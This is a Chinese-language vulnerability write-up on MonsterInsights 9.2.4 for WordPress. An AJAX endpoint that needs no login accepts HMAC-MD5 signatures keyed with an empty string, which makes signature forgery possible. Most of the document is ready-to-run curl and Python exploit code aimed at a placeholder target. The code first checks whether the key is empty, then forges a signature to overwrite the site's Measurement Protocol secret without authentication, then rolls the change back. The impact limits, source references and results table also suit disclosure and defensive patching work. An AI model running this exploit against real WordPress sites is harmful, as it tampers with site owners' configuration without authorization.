# MonsterInsights 9.2.4 空 site_key → HMAC-MD5 签名离线伪造（未认证覆盖 MP secret）

## 1. 漏洞原理

WordPress 插件 `google-analytics-for-wordpress`（MonsterInsights）9.2.4 在 `includes/admin/api-auth.php` 注册了无 `nopriv` 也无需登录的 AJAX 动作：

```php
// includes/admin/api-auth.php:44
add_action('wp_ajax_nopriv_monsterinsights_push_mp_token', ...);
```

handler（约 764–798 行）流程：

1. 取 `timestamp`，与服务端 `time()` 比较，差值需 < 1000s；
2. 用 `http_build_query(['mp_token'=>..., 'timestamp'=>...])` 重建待签串；
3. `hash_hmac('md5', $string, $auth->get_key())`；
4. `hash_equals($expected, $_POST['signature'])` 通过后写 `set_measurement_protocol_secret()`。

`includes/auth.php:277` 中 `get_key()` 在插件未接入 GA 时返回**空字符串**。于是密钥 = `""`，任何人不持有任何秘密即可离线算出合法签名。全程无 nonce、无 `current_user_can`。

同根因的只读 oracle：`wp_ajax_nopriv_monsterinsights_get_plugin_info` 在空 key 下 `hash_equals('', '')` 恒成立（传 `key=` 空值即通过），匿名回 `v4` / `has_mp_secret` / `plugin_version`。

## 2. 前置条件

- WordPress + MonsterInsights 9.2.4（源码核对版本；9.2.4 < 11.1.0）；
- 站点未接入 Google Analytics，即 `auth->get_key() === ''`（用空 key oracle 判定）；
- 目标可达 `/wp-admin/admin-ajax.php`；无需账号、Cookie、nonce；
- 本地与服务端时间差 < 1000 秒。

## 3. 复现（curl / python）

```bash
T=https://<TARGET>
AJAX=$T/wp-admin/admin-ajax.php

# ① 空 key oracle：判定密钥是否为空串
curl -s --noproxy '*' -X POST "$AJAX" \
  --data 'action=monsterinsights_get_plugin_info&key='
# 200 {"v4":"","has_mp_secret":true,"plugin_version":"9.2.4"}
#   401 Invalid site key  → 已接 GA，get_key() 非空，本路线不成立

TS=$(date +%s)
TOKEN=miprobe1

# ② 阴性对照：错误签名必须被拒
curl -s -X POST "$AJAX" \
  --data "action=monsterinsights_push_mp_token&mp_token=$TOKEN&timestamp=$TS&signature=00000000000000000000000000000000"
# {"success":false,"data":[{"code":"monsterinsights_mp_token_invalid_signature","message":""}]}

# ③ 离线伪造：key = 空串
SIG=$(python3 -c "import hmac,hashlib,sys;print(hmac.new(b'',f'mp_token={sys.argv[2]}&timestamp={sys.argv[1]}'.encode(),hashlib.md5).hexdigest())" "$TS" "$TOKEN")
curl -s -X POST "$AJAX" \
  --data "action=monsterinsights_push_mp_token&mp_token=$TOKEN&timestamp=$TS&signature=$SIG"
# {"success":true}   ← 未认证写入 Measurement Protocol secret

# ④ 回退为空值并复核
TS2=$(date +%s)
SIG2=$(python3 -c "import hmac,hashlib,sys;print(hmac.new(b'',f'mp_token=&timestamp={sys.argv[1]}'.encode(),hashlib.md5).hexdigest())" "$TS2")
curl -s -X POST "$AJAX" --data "action=monsterinsights_push_mp_token&mp_token=&timestamp=$TS2&signature=$SIG2"
curl -s -X POST "$AJAX" --data 'action=monsterinsights_get_plugin_info&key='
# {"v4":"","has_mp_secret":false,"plugin_version":"9.2.4"}  ← 由 true 变 false，写入生效
```

Python 版（更稳，避免 shell 引号）：

```python
#!/usr/bin/env python3
import hmac, hashlib, time, sys, requests

TARGET = "https://<TARGET>"
AJAX   = TARGET.rstrip("/") + "/wp-admin/admin-ajax.php"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})

def sgn(tok, ts, key=b""):
    data = f"mp_token={tok}&timestamp={ts}".encode()
    return hmac.new(key, data, hashlib.md5).hexdigest()

# 1) 前置判定
r = S.post(AJAX, data={"action": "monsterinsights_get_plugin_info", "key": ""}, timeout=15)
print("[oracle]", r.status_code, r.text)
if r.status_code != 200 or '"plugin_version"' not in r.text:
    sys.exit("空 key oracle 未通过：get_key() 可能非空，停止")

# 2) 对照
ts = int(time.time())
r = S.post(AJAX, data={"action": "monsterinsights_push_mp_token",
                       "mp_token": "miprobe1", "timestamp": ts,
                       "signature": "0" * 32}, timeout=15)
print("[ctrl]", r.status_code, r.text)

# 3) 伪造写入
sig = sgn("miprobe1", ts)
r = S.post(AJAX, data={"action": "monsterinsights_push_mp_token",
                       "mp_token": "miprobe1", "timestamp": ts,
                       "signature": sig}, timeout=15)
print("[forged]", r.status_code, r.text)   # 期望 {"success":true}

# 4) 回退
ts2 = int(time.time())
r = S.post(AJAX, data={"action": "monsterinsights_push_mp_token",
                       "mp_token": "", "timestamp": ts2,
                       "signature": sgn("", ts2)}, timeout=15)
print("[rollback]", r.status_code, r.text)
print("[verify]", S.post(AJAX, data={"action": "monsterinsights_get_plugin_info",
                                    "key": ""}, timeout=15).text)
```

## 4. 判据表

| 现象 | 结论 |
|---|---|
| `get_plugin_info&key=` → 200，含 `plugin_version` | 空 key 通过 hash_equals ⇒ HMAC 密钥为空串，可打 |
| `get_plugin_info&key=` → 401 `Invalid site key` | 已接 GA，密钥非空，签名不可离线复算，停止 |
| push_mp_token + 全 0 签名 → `monsterinsights_mp_token_invalid_signature` | 验签逻辑真实执行（阴性对照成立） |
| push_mp_token + 空密钥签名 → `{"success":true}` | 未认证签名绕过成功，MP secret 被写入 |
| `is_installed` → `{"version":"9.2.4","pro":false}` | 版本确认 |

## 5. 影响与边界

- 实际影响：未认证、可重复地覆盖站点 Measurement Protocol secret（写配置），属于配置篡改 / 认证校验失效；写入后可通过同样方式写空值回退。
- 原始 secret 匿名不可读（`has_mp_secret` 只给布尔），不能据此窃取 GA 数据。
- 不涉及 SQL 注入、文件写入或代码执行；不能升级为接管站点。
- 若站点已接 GA（key 非空），该密钥是 GA 侧随机凭据，本路线不可离线复算，不要在这条路上继续耗预算。

## 6. 源码依据

```
includes/admin/api-auth.php:44      add_action('wp_ajax_nopriv_monsterinsights_push_mp_token', ...)
includes/admin/api-auth.php:764-798 timestamp 校验 → hash_hmac('md5', http_build_query([...]), auth->get_key()) → set_measurement_protocol_secret()
includes/auth.php:277               get_key() 空则返回 ''
无 nonce 校验、无 current_user_can 校验
```

版本可比对 wordpress.org 官方 `google-analytics-for-wordpress.9.2.4.zip` 静态核对。